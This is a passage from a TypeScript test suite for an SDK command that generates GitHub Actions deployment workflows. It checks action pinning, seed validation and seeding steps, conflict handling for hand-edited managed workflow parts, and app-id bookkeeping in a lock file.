    expect(ACTIONS_VERSION).toMatch(/^v\d+\.\d+\.\d+$/);

    for (const { content } of renderedTemplates()) {
      const refs = [
        ...content.matchAll(/tailor-platform\/actions\/\S+?@(\S+?)(?:\s+#\s+(\S+))?(?=\s|$)/g),
      ];
      expect(refs.length).toBeGreaterThan(0);
      for (const [, sha, version] of refs) {
        expect({ sha, version }).toEqual({
          sha: ACTIONS_SHA,
          version: ACTIONS_VERSION,
        });
      }
    }
  });

  test("pins the actions the autofix workflow shares with the deploy workflows identically", () => {
    const pinsOf = (content: string) =>
      new Map([...content.matchAll(/uses: (\S+?)@(\S+)/g)].map(([, action, ref]) => [action, ref]));
    const deploy = pinsOf(
      renderedTemplates().find(({ name }) => name === "branch/pr-artifacts")?.content ?? "",
    );
    const shared = renderedTemplates()
      .filter(({ template }) => template === "autofix")
      .flatMap(({ content }) => [...pinsOf(content)].filter(([action]) => deploy.has(action)));

    expect(new Set(shared.map(([action]) => action))).toEqual(
      new Set([
        "actions/checkout",
        "actions/setup-node",
        "actions/upload-artifact",
        "actions/download-artifact",
        "tailor-platform/actions/env-check",
        "tailor-platform/actions/setup",
        "tailor-platform/actions/install",
      ]),
    );
    expect(shared.filter(([action, ref]) => ref !== deploy.get(action))).toEqual([]);
  });

  test("Renovate's custom manager regex actually matches this file's ACTIONS_SHA/ACTIONS_VERSION declarations", () => {
    const manager = RENOVATE_MANAGERS.find((m) =>
      m.managerFilePatterns.some((p) => p.includes("templates")),
    );
    expect(manager).toBeDefined();

    const templatesSource = fs.readFileSync(path.join(import.meta.dirname, "templates.ts"), "utf8");
    const match = new RegExp(manager!.matchStrings[0]).exec(templatesSource);

    expect(match?.groups).toEqual({
      currentDigest: ACTIONS_SHA,
      currentValue: ACTIONS_VERSION,
    });
  });
});

describe("drift check failure policy", () => {
  const driftCheckJobs: Record<WorkflowTemplate, string | null> = {
    branch: "tailor-plan",
    tag: "tailor-plan",
    preview: "tailor-preview-deploy",
    "preview-cleanup": null,
    autofix: null,
  };

  test.each(renderedTemplates())(
    "$name checks drift only in its plan or deploy job, with the repository opt-in",
    ({ template, content }) => {
      const driftSteps = Object.entries((parseYAML(content) as GeneratedWorkflow).jobs).flatMap(
        ([jobId, job]) =>
          job.steps
            .filter((step) => step.id === "tailor-drift-check")
            .map((step) => ({ jobId, with: step.with })),
      );

      const jobId = driftCheckJobs[template];
      expect(driftSteps.map((step) => step.jobId)).toEqual(jobId === null ? [] : [jobId]);
      for (const step of driftSteps) {
        expect(step.with).toMatchObject({
          "fail-on-drift": "${{ vars.TAILOR_PLATFORM_FAIL_ON_DRIFT == 'true' }}",
        });
      }
    },
  );
});

describe("seed validation step", () => {
  test.each([
    ["pnpm", "pnpm exec tailor seed validate --no-base=false --upsert=false"],
    ["npm", "npx @tailor-platform/sdk seed validate --no-base=false --upsert=false"],
    ["yarn", "yarn tailor seed validate --no-base=false --upsert=false"],
    ["bun", "bun run tailor seed validate --no-base=false --upsert=false"],
  ] as const)(
    "uses the installed CLI for %s in branch and tag workflows",
    (packageManager, run) => {
      const workflows = [
        {
          content: renderBranchWorkflow({
            ...branchBase,
            packageManager,
            seedValidate: true,
            workingDirectory: "apps/api",
          }).content,
          password:
            "${{ github.event_name == 'pull_request' && 'validate-only' || secrets.SEED_USER_PASSWORD }}",
        },
        {
          content: renderTagWorkflow({
            ...tagBase,
            packageManager,
            seedValidate: true,
            workingDirectory: "apps/api",
          }).content,
          password: "${{ secrets.SEED_USER_PASSWORD }}",
        },
      ];

      for (const { content, password } of workflows) {
        const workflow = parseYAML(content) as GeneratedWorkflow;
        const seedValidateStep = workflow.jobs["tailor-plan"]?.steps.find(
          (step) => step.id === "tailor-seed-validate",
        );

        expect(seedValidateStep).toEqual({
          id: "tailor-seed-validate",
          run,
          env: { SEED_USER_PASSWORD: password },
          "working-directory": "apps/api",
        });
        expect(content).not.toContain("tailor-platform/actions/seed-validate@");
        expect(content).not.toContain(".tailor-sdk/exec.mjs");
      }
    },
  );
});

describe("seed step", () => {
  const stepsOf = (content: string, job: string): Array<Record<string, unknown>> =>
    (parseYAML(content) as GeneratedWorkflow).jobs[job]?.steps ?? [];
  const idsOf = (steps: Array<Record<string, unknown>>): unknown[] => steps.map((s) => s.id);

  test("validates branch seed data before deploy when deploy events skip the plan job", () => {
    const { content, generatedIds } = renderBranchWorkflow({
      ...branchBase,
      workingDirectory: "apps/api",
      seedValidate: true,
      seed: { datasets: ["preview"] },
    });
    const workflow = parseYAML(content) as GeneratedWorkflow;
    expect(workflow.jobs["tailor-plan"]?.if).toContain("github.event_name == 'pull_request'");
    expect(workflow.jobs["tailor-deploy"]?.if).toContain("github.event_name == 'push'");
    const steps = stepsOf(content, "tailor-deploy");
    const ids = idsOf(steps);
    const validationIndex = ids.indexOf("tailor-seed-validate");
    expect(validationIndex).toBeGreaterThan(-1);
    expect(validationIndex).toBeLessThan(ids.indexOf("tailor-apply"));
    expect(steps[validationIndex]).toEqual({
      id: "tailor-seed-validate",
      run: "pnpm exec tailor seed validate --no-base=false --upsert --dataset preview",
      env: { SEED_USER_PASSWORD: "${{ secrets.SEED_USER_PASSWORD }}" },
      "working-directory": "apps/api",
    });
    expect(generatedIds).toContain("tailor-deploy/tailor-seed-validate");

    const tag = renderTagWorkflow({ ...tagBase, seedValidate: true, seed: { datasets: [] } });
    expect(idsOf(stepsOf(tag.content, "tailor-deploy"))).not.toContain("tailor-seed-validate");
    const withoutSeed = renderBranchWorkflow({ ...branchBase, seedValidate: true });
    expect(idsOf(stepsOf(withoutSeed.content, "tailor-deploy"))).not.toContain(
      "tailor-seed-validate",
    );
    expect(withoutSeed.generatedIds).not.toContain("tailor-deploy/tailor-seed-validate");
  });

  test("branch and tag workflows seed after the apply step without repeating validation", () => {
    const rendered = [
      renderBranchWorkflow({
        ...branchBase,
        workingDirectory: "apps/api",
        seedValidate: true,
        seed: { datasets: [] },
      }),
      renderTagWorkflow({
        ...tagBase,
        workingDirectory: "apps/api",
        seedValidate: true,
        seed: { datasets: [] },
      }),
    ];

    for (const { content, generatedIds } of rendered) {
      const steps = stepsOf(content, "tailor-deploy");
      const index = idsOf(steps).indexOf("tailor-seed");
      expect(idsOf(steps)[index - 1]).toBe("tailor-apply");
      expect(steps[index]).toEqual({
        id: "tailor-seed",
        shell: "bash",
        "working-directory": "apps/api",
        env: {
          TAILOR_PLATFORM_WORKSPACE_ID: "${{ vars.TAILOR_PLATFORM_WORKSPACE_ID }}",
          SEED_USER_PASSWORD: "${{ secrets.SEED_USER_PASSWORD }}",
        },
        run: "pnpm exec tailor seed apply --upsert --truncate=false --skip-idp=false --no-base=false\n",
      });
      expect(generatedIds).toContain("tailor-deploy/tailor-seed");
      expect(
        stepsOf(content, "tailor-plan").find((step) => step.id === "tailor-seed-validate")?.run,
      ).toBe("pnpm exec tailor seed validate --no-base=false --upsert");
      expect(content).not.toMatch(NO_MARKER);
    }
  });

  test("the preview workflow reseeds the preview workspace with --truncate before commenting", () => {
    const { content, generatedIds } = renderPreviewWorkflow({
      workspaceName: "my-app",
      branch: "main",
      environment: "my-app",
      packageManager: "npm",
      region: "us-west",
      seed: { datasets: [] },
    });

    const steps = stepsOf(content, "tailor-preview-deploy");
    const index = idsOf(steps).indexOf("tailor-seed");
    expect(idsOf(steps).slice(index - 1, index + 2)).toEqual([
      "tailor-preview-deploy",
      "tailor-seed",
      "tailor-preview-comment",
    ]);
    expect(steps[index]).toEqual({
      id: "tailor-seed",
      shell: "bash",
      env: {
        TAILOR_PLATFORM_WORKSPACE_ID: "${{ steps.tailor-preview-deploy.outputs.workspace-id }}",
        SEED_USER_PASSWORD: "${{ secrets.SEED_USER_PASSWORD }}",
      },
      run:
        "npx @tailor-platform/sdk seed validate --upsert=false --no-base=false\n" +
        "npx @tailor-platform/sdk seed apply --truncate --yes --upsert=false --skip-idp=false --no-base=false\n",
    });
    expect(generatedIds).toContain("tailor-preview-deploy/tailor-seed");
    expect(content).not.toMatch(NO_MARKER);
  });

  test("passes the datasets to the seed step and to the plan job's validation", () => {
    const { content } = renderBranchWorkflow({
      ...branchBase,
      seedValidate: true,
      seed: { datasets: ["preview", "local"] },
    });

    const validate = stepsOf(content, "tailor-plan").find((s) => s.id === "tailor-seed-validate");
    expect(validate?.run).toBe(
      "pnpm exec tailor seed validate --no-base=false --upsert --dataset preview --dataset local",
    );
    const seed = stepsOf(content, "tailor-deploy").find((s) => s.id === "tailor-seed");
    expect(seed?.run).toBe(
      "pnpm exec tailor seed apply --upsert --truncate=false --skip-idp=false --no-base=false --dataset preview --dataset local\n",
    );
  });

  test("leaves the seed step out unless seeding is enabled", () => {
    const rendered = [
      renderBranchWorkflow(branchBase),
      renderTagWorkflow(tagBase),
      renderPreviewWorkflow({
        workspaceName: "my-app",
        branch: "main",
        environment: "my-app",
        packageManager: "pnpm",
        region: "us-west",
      }),
    ];

    for (const { content, generatedIds } of rendered) {
      expect(content).not.toContain("tailor-seed\n");
      expect(content).not.toContain("seed apply");
      expect(content).not.toContain("seed-data");
      expect(generatedIds.filter((id) => id.endsWith("/tailor-seed"))).toEqual([]);
    }
  });
});

describe("detectDefaultBranch", () => {
  test("strips the origin/ prefix", () => {
    const run = vi.fn().mockReturnValue("origin/main");
    expect(detectDefaultBranch("/repo", run)).toBe("main");
  });

  test("throws an AI-first error when the ref is missing", () => {
    const run = vi.fn().mockReturnValue(null);
    expect(() => detectDefaultBranch("/repo", run)).toThrow(/--branch|set-head/);
  });

  test("suggests the caller's branch flag in the remediation hint", () => {
    const run = vi.fn().mockReturnValue(null);
    expect(() => detectDefaultBranch("/repo", run, "--target")).toThrow(/--target/);
  });
});

describe("decideAction", () => {
  const rendered = renderBranchWorkflow(branchBase);
  const target = {
    kind: "branch" as const,
    workspaceName: "my-app",
    file: ".github/workflows/tailor-my-app.yml",
    templateVersion: 1,
    inputs: {} as never,
    generatedIds: rendered.generatedIds,
    contentHash: computeManagedHash(rendered.content, rendered.generatedIds),
  };
  const legacyTarget = { ...target, contentHash: hashContent("name: managed\n") };
  const withUserStep = rendered.content.replace(
    "      - id: tailor-apply\n",
    "      - name: Mine\n        run: echo mine\n      - id: tailor-apply\n",
  );
  const managedEdit = rendered.content.replace('branches: ["main"]', 'branches: ["dev"]');

  test.each([
    ["create: no lock entry, no file", undefined, false, null, false, { action: "create" }],
    [
      "conflict: no lock entry but file exists",
      undefined,
      true,
      "x",
      false,
      { action: "conflict" },
    ],
    ["--force adopts an unmanaged file", undefined, true, "x", true, { action: "adopt" }],
    [
      "regenerate: managed parts unchanged",
      target,
      true,
      withUserStep,
      false,
      { action: "regenerate", force: false },
    ],
    [
      "--force carries over when managed parts are unchanged",
      target,
      true,
      withUserStep,
      true,
      { action: "regenerate", force: true },
    ],
    ["conflict: managed parts edited", target, true, managedEdit, false, { action: "conflict" }],
    [
      "--force resets managed edits",
      target,
      true,
      managedEdit,
      true,
      { action: "regenerate", force: true },
    ],
    ["conflict: invalid YAML", target, true, "jobs: [", false, { action: "conflict" }],
    ["--force replaces invalid YAML", target, true, "jobs: [", true, { action: "adopt" }],
    ["restore: lock entry, file missing", target, false, null, false, { action: "restore" }],
    [
      "regenerate: legacy whole-file hash matches",
      legacyTarget,
      true,
      "name: managed\n",
      false,
      { action: "regenerate", force: false },
    ],
    [
      "conflict: legacy whole-file hash differs",
      legacyTarget,
      true,
      "name: edited\n",
      false,
      { action: "conflict" },
    ],
  ] as const)("%s", (_name, existing, fileExists, currentContent, force, expected) => {
    expect(decideAction({ existing, fileExists, currentContent, force })).toMatchObject(expected);
  });

  test.each([
    ["an older whole-file", legacyTarget, /older setup version.*--force once/],
    ["a managed-part", target, /SDK-managed parts/],
  ])("explains a hand edit against %s lock hash", (_name, existing, reason) => {
    expect(
      decideAction({ existing, fileExists: true, currentContent: managedEdit, force: false }),
    ).toEqual({ action: "conflict", reason: expect.stringMatching(reason) });
  });
});

describe("setupTarget (integration)", () => {
  let testDir: string;

  const writeConfig = (body: string): void => {
    fs.writeFileSync(path.join(testDir, "tailor.config.ts"), body, "utf-8");
  };

  const baseOptions = (overrides: Partial<BranchSetupOptions> = {}): BranchSetupOptions => ({
    kind: "branch",
    erdPreview: false,
    dir: ".",
    force: false,
    outputDir: testDir,
    branch: "main",
    gitRunner: () => "origin/main",
    loadConfigName: async () => "cfg-app",
    loadConfigId: async () => undefined,
    ...overrides,
  });

  type PreviewOptions = Extract<SetupTargetOptions, { kind: "preview" }>;
  const previewOptions = (overrides: Partial<PreviewOptions> = {}): PreviewOptions => ({
    kind: "preview",
    region: "us-west",
    dir: ".",
    force: false,
    outputDir: testDir,
    gitRunner: () => "origin/main",
    loadConfigName: async () => "cfg-app",
    loadConfigId: async () => undefined,
    ...overrides,
  });

  aroundEach(async (runTest) => {
    using tmp = tempDir("setup-gh-");
    testDir = tmp.dir;
    fs.writeFileSync(path.join(testDir, "pnpm-lock.yaml"), "");
    writeConfig(
      `import { defineConfig } from "@tailor-platform/sdk";\nexport default defineConfig({ name: "cfg-app" });\n`,
    );
    await runTest();
  });

  test("generates a workflow + lock and derives the name from config", async () => {
    await setupTarget(baseOptions({ workspaceName: undefined }));
    const wf = path.join(testDir, ".github/workflows/tailor-cfg-app.yml");
    expect(fs.existsSync(wf)).toBe(true);
    const lock = readLock(testDir);
    expect(lock?.targets).toHaveLength(1);
    expect(lock?.targets[0]).toMatchObject({ kind: "branch", workspaceName: "cfg-app" });
    const target = lock?.targets[0];
    expect(target?.contentHash).toBe(
      computeManagedHash(fs.readFileSync(wf, "utf-8"), target?.generatedIds ?? []),
    );
  });

  test("defaults the environment to the workspace name", async () => {
    await setupTarget(baseOptions({ workspaceName: "my-app" }));
    const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8");
    expect(wf.match(/environment: my-app/g)).toHaveLength(2);
    expect(readLock(testDir)?.targets[0]?.inputs.environment).toBe("my-app");
  });

  test("uses an explicit --environment over the workspace name", async () => {
    await setupTarget(baseOptions({ workspaceName: "my-app", environment: "production" }));
    const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8");
    expect(wf).toContain("environment: production");
    expect(readLock(testDir)?.targets[0]?.inputs.environment).toBe("production");
  });

  test("runs the plan job in <environment>-plan with --split-plan-environment and records it in the lock", async () => {
    await setupTarget(
      baseOptions({ workspaceName: "my-app", environment: "stg", splitPlanEnvironment: true }),
    );
    const { jobs } = parseYAML(
      fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8"),
    ) as Workflow;

    expect(jobs["tailor-plan"]?.environment).toBe("stg-plan");
    expect(jobs["tailor-deploy"]?.environment).toBe("stg");
    expect(readLock(testDir)?.targets[0]?.inputs).toMatchObject({
      environment: "stg",
      splitPlanEnvironment: true,
    });
  });

  test("warns once when a split plan environment is another target's environment", async () => {
    await setupTarget(baseOptions({ workspaceName: "other", environment: "stg-plan" }));
    const split = baseOptions({
      workspaceName: "my-app",
      environment: "stg",
      splitPlanEnvironment: true,
    });
    using warn = vi.spyOn(logger, "warn").mockImplementation(() => {});

    await setupTarget(split);
    await setupTarget(split);

    expect(warn.mock.calls).toEqual([
      [
        expect.stringMatching(
          /^GitHub Environment "stg-plan" is used by both branch my-app \(plan\) and branch other,/,
        ),
      ],
    ]);
  });

  test("records a package manager detected from the root lockfile as auto-detected", async () => {
    await setupTarget(baseOptions({ workspaceName: "my-app" }));
    const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8");
    expect(wf).toContain("package-manager: pnpm");
    expect(readLock(testDir)?.targets[0]?.inputs).toMatchObject({
      packageManager: "pnpm",
      packageManagerAutoDetected: true,
    });
  });

  test("uses an explicit --package-manager over the root lockfile", async () => {
    await setupTarget(baseOptions({ workspaceName: "my-app", packageManager: "yarn" }));
    const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8");
    expect(wf).toContain("package-manager: yarn");
    expect(wf).not.toContain("package-manager: pnpm");
    expect(readLock(testDir)?.targets[0]?.inputs).toMatchObject({
      packageManager: "yarn",
      packageManagerAutoDetected: false,
    });
  });

  test("refuses a workspace named autofix while the autofix workflow owns its file", async () => {
    writeLock(testDir, {
      version: LOCK_VERSION,
      targets: [],
      autofix: autofixLockEntry("github-token"),
    });
    const file = path.join(testDir, AUTOFIX_WORKFLOW_FILE);
    fs.mkdirSync(path.dirname(file), { recursive: true });
    fs.writeFileSync(file, "name: autofix\n");

    await expect(
      setupTarget(baseOptions({ workspaceName: "autofix", force: true })),
    ).rejects.toThrow(/The autofix workflow already owns \.github\/workflows\/tailor-autofix\.yml/);
    expect(fs.readFileSync(file, "utf-8")).toBe("name: autofix\n");
    expect(readLock(testDir)?.targets).toEqual([]);
  });

  test("stops before loading the config, without writing anything, when no package manager can be detected", async () => {
    fs.rmSync(path.join(testDir, "pnpm-lock.yaml"));
    const loadConfigName = vi.fn(async () => "cfg-app");

    await expect(setupTarget(baseOptions({ loadConfigName }))).rejects.toThrow(
      /Could not detect the package manager[\s\S]*--package-manager/,
    );
    expect(loadConfigName).not.toHaveBeenCalled();
    expect(fs.existsSync(path.join(testDir, ".github"))).toBe(false);
  });

  test("records ERD preview namespaces in the generated workflow and lock", async () => {
    await setupTarget(
      baseOptions({
        workspaceName: "my-app",
        erdPreview: true,
        loadErdNamespaces: async () => ["tailordb", "analyticsdb"],
      }),
    );

    const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8");
    const lock = readLock(testDir);
    expect(wf).toContain("tailor-erd-preview:");
    expect(wf).toContain(
      "namespace: ${{ fromJSON(needs.tailor-erd-preview-matrix.outputs.namespaces) }}",
    );
    expect(lock?.targets[0]?.inputs.erdPreview).toBe(true);
    expect(lock?.targets[0]?.inputs.erdNamespaces).toEqual(["tailordb", "analyticsdb"]);
  });

  test("rejects ERD preview when no owned TailorDB namespaces exist, before detecting the branch", async () => {
    await expect(
      setupTarget(
        baseOptions({
          workspaceName: "my-app",
          erdPreview: true,
          loadErdNamespaces: async () => [],
          branch: undefined,
          gitRunner: () => {
            throw new Error("no origin/HEAD");
          },
        }),
      ),
    ).rejects.toThrow(/No TailorDB namespaces/);
  });

  test.each<[string, () => SetupTargetOptions, string[]]>([
    [
      "branch",
      () => baseOptions({ splitPlanEnvironment: false }),
      [
        "branch",
        "branchAutoDetected",
        "tagPattern",
        "environment",
        "dir",
        "packageManager",
        "packageManagerAutoDetected",
        "erdPreview",
        "migrationDriftCheck",
        "seedValidate",
        "restrictDispatch",
      ],
    ],
    [
      "branch with its optional jobs",
      () => {
        fs.mkdirSync(path.join(testDir, "apps/api"), { recursive: true });
        fs.copyFileSync(
          path.join(testDir, "tailor.config.ts"),
          path.join(testDir, "apps/api/tailor.config.ts"),
        );
        return baseOptions({
          dir: "apps/api",
          erdPreview: true,
          loadErdNamespaces: async () => ["tailordb"],
          prArtifacts: true,
          architecturePreview: true,
          migrationTest: true,
          migrationTestEnvironment: "migration-test",
          migrationTestData: "seed",
          loadHasMigrations: async () => true,
          splitPlanEnvironment: true,
          extraPaths: ["packages/shared/**"],
          seed: { datasets: [] },
          loadSeedSettings: async () => ({
            machineUserName: "seeder",
            datasets: {},
            dataDir: path.join(testDir, "apps/api"),
          }),
        });
      },
      [
        "branch",
        "branchAutoDetected",
        "tagPattern",
        "environment",
        "dir",
        "packageManager",
        "packageManagerAutoDetected",
        "erdPreview",
        "erdNamespaces",
        "prArtifacts",
        "architecturePreview",
        "migrationTest",
        "migrationTestLabel",
        "migrationTestEnvironment",
        "migrationTestData",
        "splitPlanEnvironment",
        "paths",
        "migrationDriftCheck",
        "seedValidate",
        "restrictDispatch",
        "seed",
      ],
    ],
    [
      "tag",
      () => ({ ...baseOptions(), kind: "tag", tagPattern: "v*" }),
      [
        "branch",
        "tagPattern",
        "environment",
        "dir",
        "packageManager",
        "packageManagerAutoDetected",
        "erdPreview",
        "migrationDriftCheck",
        "seedValidate",
        "restrictDispatch",
      ],
    ],
    [
      "preview",
      () => previewOptions(),
      [
        "branch",
        "branchAutoDetected",
        "tagPattern",
        "environment",
        "dir",
        "packageManager",
        "packageManagerAutoDetected",
        "region",
        "require",
        "erdPreview",
      ],
    ],
  ])("records only the inputs of a %s target, in a fixed order", async (_name, options, keys) => {
    await setupTarget(options());

    const lock = JSON.parse(
      fs.readFileSync(path.join(testDir, ".github/tailor.lock"), "utf-8"),
    ) as { targets: [{ inputs: object }] };
    expect(Object.keys(lock.targets[0].inputs)).toEqual(keys);
  });

  const UUID = /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/;
  const EXISTING_ID = "c98794dd-9bf1-480f-a5c9-bf92b3679d42";

  test("records a generated app id in the lock, prints it, and leaves the config alone", async () => {
    const before = fs.readFileSync(path.join(testDir, "tailor.config.ts"), "utf-8");
    using info = vi.spyOn(logger, "info").mockImplementation(() => {});
    await setupTarget(baseOptions({ workspaceName: "my-app" }));
    const lock = readLock(testDir);
    const id = lock?.appIds?.["tailor.config.ts"];
    expect(lock?.version).toBe(2);
    expect(id).toMatch(UUID);
    expect(info.mock.calls).toEqual([[`Generated app id for tailor.config.ts: ${id}`]]);
    expect(fs.readFileSync(path.join(testDir, "tailor.config.ts"), "utf-8")).toBe(before);
  });

  test("keys the app id by the config path under --dir", async () => {
    fs.mkdirSync(path.join(testDir, "apps/api"), { recursive: true });
    fs.writeFileSync(
      path.join(testDir, "apps/api/tailor.config.ts"),
      `import { defineConfig } from "@tailor-platform/sdk";\nexport default defineConfig({ name: "api" });\n`,
    );
    await setupTarget(baseOptions({ workspaceName: "api", dir: "./apps/api/" }));
    expect(Object.keys(readLock(testDir)?.appIds ?? {})).toEqual(["apps/api/tailor.config.ts"]);
  });

  test("moves an existing config id into the lock, deletes it from the config, and says so", async () => {
    writeConfig(
      `import { defineConfig } from "@tailor-platform/sdk";
export default defineConfig({
  // SDK-managed app id — do not edit, except when copying this config to a separate app.
  id: "${EXISTING_ID}",
  name: "cfg-app",
});
`,
    );
    using info = vi.spyOn(logger, "info").mockImplementation(() => {});
    await setupTarget(
      baseOptions({ workspaceName: "my-app", loadConfigId: async () => EXISTING_ID }),
    );
    expect(info.mock.calls).toEqual([
      ["Moved the app id of tailor.config.ts from the config into .github/tailor.lock."],
    ]);
    expect(readLock(testDir)?.appIds).toEqual({ "tailor.config.ts": EXISTING_ID });
    expect(fs.readFileSync(path.join(testDir, "tailor.config.ts"), "utf-8")).toBe(
      `import { defineConfig } from "@tailor-platform/sdk";
export default defineConfig({
  name: "cfg-app",
});
`,
    );
  });

  describe("a config whose app directory may have moved", () => {
    const orphanLock = () =>
      writeLock(testDir, {
        version: 2,
        targets: [],
        appIds: { "apps/old/tailor.config.ts": EXISTING_ID },
      });

    test("asks whether it moved, then prints the app id it keeps", async () => {
      orphanLock();
      vi.mocked(canPrompt).mockReturnValueOnce(true);
      vi.mocked(prompt.confirm).mockClear().mockResolvedValueOnce(true);
      using warn = vi.spyOn(logger, "warn").mockImplementation(() => {});
      using info = vi.spyOn(logger, "info").mockImplementation(() => {});

      await setupTarget(baseOptions({ workspaceName: "my-app" }));

      expect(warn.mock.calls).toEqual([
        [
          ".github/tailor.lock records an app id for apps/old/tailor.config.ts, which no " +
            "longer exists, and tailor.config.ts has none.",
        ],
      ]);
      expect(prompt.confirm).toHaveBeenCalledWith({
        message:
          "Was apps/old/tailor.config.ts moved to tailor.config.ts? Yes keeps its app id; no " +
          "assigns a fresh one.",
        default: false,
      });
      expect(info.mock.calls).toEqual([
        [`Keeping the app id of apps/old/tailor.config.ts for tailor.config.ts: ${EXISTING_ID}`],
      ]);
      expect(warn.mock.invocationCallOrder[0]).toBeLessThan(
        vi.mocked(prompt.confirm).mock.invocationCallOrder[0] ?? 0,
      );
      expect(readLock(testDir)?.appIds).toEqual({ "tailor.config.ts": EXISTING_ID });
    });

    test("stops without asking when it cannot prompt", async () => {
      orphanLock();
      vi.mocked(prompt.confirm).mockClear();

      await expect(setupTarget(baseOptions({ workspaceName: "my-app" }))).rejects.toMatchObject({
        code: "APP_ID_NOT_RECORDED",
        suggestion: expect.stringMatching(/re-key/),
      });
      expect(prompt.confirm).not.toHaveBeenCalled();
    });
  });

  test("keeps the recorded app id and other entries across reruns", async () => {
    const opts = baseOptions({ workspaceName: "my-app" });
    await setupTarget(opts);
    const first = readLock(testDir);
    const other = "11111111-1111-4111-8111-111111111111";
    writeLock(testDir, {
      ...(first as NonNullable<typeof first>),
      appIds: { ...first?.appIds, "apps/other/tailor.config.ts": other },
    });
    fs.mkdirSync(path.join(testDir, "apps/other"), { recursive: true });
    fs.writeFileSync(path.join(testDir, "apps/other/tailor.config.ts"), "");

    await setupTarget({ ...opts, force: true });
    expect(readLock(testDir)?.appIds).toEqual({
      "tailor.config.ts": first?.appIds?.["tailor.config.ts"],
      "apps/other/tailor.config.ts": other,
    });
  });

  test("refuses to record an app id when a nearer lock governs the config", async () => {
    fs.mkdirSync(path.join(testDir, "apps/api/.github"), { recursive: true });
    fs.writeFileSync(
      path.join(testDir, "apps/api/.github/tailor.lock"),
      `${JSON.stringify({ version: 2, targets: [] }, null, 2)}\n`,
    );
    fs.writeFileSync(
      path.join(testDir, "apps/api/tailor.config.ts"),
      `import { defineConfig } from "@tailor-platform/sdk";\nexport default defineConfig({ name: "api" });\n`,
    );
    await expect(
      setupTarget(baseOptions({ workspaceName: "api", dir: "apps/api" })),
    ).rejects.toThrow(/apps\/api\/.github\/tailor.lock already governs/);
    expect(fs.existsSync(path.join(testDir, ".github/tailor.lock"))).toBe(false);
  });

  test("stops before writing anything when the config id disagrees with the lock", async () => {
    await setupTarget(baseOptions({ workspaceName: "my-app" }));
    const lockBefore = fs.readFileSync(path.join(testDir, ".github/tailor.lock"), "utf-8");
    await expect(
      setupTarget(
        baseOptions({
          workspaceName: "my-app",
          force: true,
          loadConfigId: async () => EXISTING_ID,
        }),
      ),
    ).rejects.toMatchObject({
      code: "APP_ID_CONFLICT",
      suggestion: expect.stringMatching(/Neither can be chosen automatically/),
    });
    expect(fs.readFileSync(path.join(testDir, ".github/tailor.lock"), "utf-8")).toBe(lockBefore);
  });

  test("silent regenerate when hash matches", async () => {
    const opts = baseOptions({ workspaceName: "my-app" });
    await setupTarget(opts);
    await expect(setupTarget(opts)).resolves.toMatchObject({
      file: ".github/workflows/tailor-my-app.yml",
    });
  });

  test("errors on a hand edit to a managed part without --force", async () => {
    const opts = baseOptions({ workspaceName: "my-app" });
    await setupTarget(opts);
    const wf = path.join(testDir, ".github/workflows/tailor-my-app.yml");
    const generated = fs.readFileSync(wf, "utf-8");
    fs.writeFileSync(
      wf,
      generated.replace("timeout-minutes: 30", "timeout-minutes: 30\n    services: {}"),
    );
    await expect(setupTarget(opts)).rejects.toThrow(/edited by hand: "tailor-plan"\..*--force/);
    await setupTarget({ ...opts, force: true });
    expect(fs.readFileSync(wf, "utf-8")).toBe(generated);
  });

  test("records a managed hash that an older plugin cannot match", async () => {
    const opts = baseOptions({ workspaceName: "my-app" });
    await setupTarget(opts);
    const wf = fs.readFileSync(path.join(testDir, ".github/workflows/tailor-my-app.yml"), "utf-8");
    const contentHash = readLock(testDir)?.targets[0]?.contentHash ?? "";
    expect(isManagedHash(contentHash)).toBe(true);
    expect(contentHash).not.toBe(hashContent(wf));
  });

  describe("user-owned content", () => {
    const wfPath = () => path.join(testDir, ".github/workflows/tailor-my-app.yml");
    const addUserContent = (content: string): string =>
      content
        .replace(
          "      - id: tailor-apply\n",
          "      - name: Registry auth\n        run: echo auth\n      - id: tailor-apply\n",
        )
        .concat(
          "  frontend:\n    needs: tailor-deploy\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo deploy\n",
        );

    test("survives a rerun without --force", async () => {
      const opts = baseOptions({ workspaceName: "my-app" });
      await setupTarget(opts);
      const edited = addUserContent(fs.readFileSync(wfPath(), "utf-8"));
      fs.writeFileSync(wfPath(), edited);
      await setupTarget(opts);
      expect(fs.readFileSync(wfPath(), "utf-8")).toBe(edited);
    });

    test("survives --force while managed edits are reset", async () => {
      const opts = baseOptions({ workspaceName: "my-app" });
      await setupTarget(opts);
      const withUser = addUserContent(fs.readFileSync(wfPath(), "utf-8"));
      fs.writeFileSync(wfPath(), withUser.replace('branches: ["main"]', 'branches: ["dev"]'));
      await expect(setupTarget(opts)).rejects.toThrow(/--force/);
      await setupTarget({ ...opts, force: true });
      expect(fs.readFileSync(wfPath(), "utf-8")).toBe(withUser);
    });

    test("migrates a legacy whole-file lock entry and keeps the user content", async () => {
      const opts = baseOptions({ workspaceName: "my-app" });
      await setupTarget(opts);
      const edited = addUserContent(fs.readFileSync(wfPath(), "utf-8"));
      fs.writeFileSync(wfPath(), edited);
      const lock = readLock(testDir);
      const [target] = lock?.targets ?? [];
      if (!lock || !target) throw new Error("expected a lock target");
      writeLock(testDir, { ...lock, targets: [{ ...target, contentHash: hashContent(edited) }] });

      await setupTarget(opts);

      expect(fs.readFileSync(wfPath(), "utf-8")).toBe(edited);
      expect(isManagedHash(readLock(testDir)?.targets[0]?.contentHash ?? "")).toBe(true);
    });

    test("keeps the user content of a legacy entry on the first --force", async () => {
      const opts = baseOptions({ workspaceName: "my-app" });
      await setupTarget(opts);
      const generated = fs.readFileSync(wfPath(), "utf-8");
      const edited = addUserContent(generated);
      fs.writeFileSync(wfPath(), edited.replaceAll("tailor-slack-prereq", "slack-prereq"));
      const lock = readLock(testDir);
      const [target] = lock?.targets ?? [];
      if (!lock || !target) throw new Error("expected a lock target");
      writeLock(testDir, {
        ...lock,
        targets: [
          {
            ...target,
            contentHash: hashContent(generated),
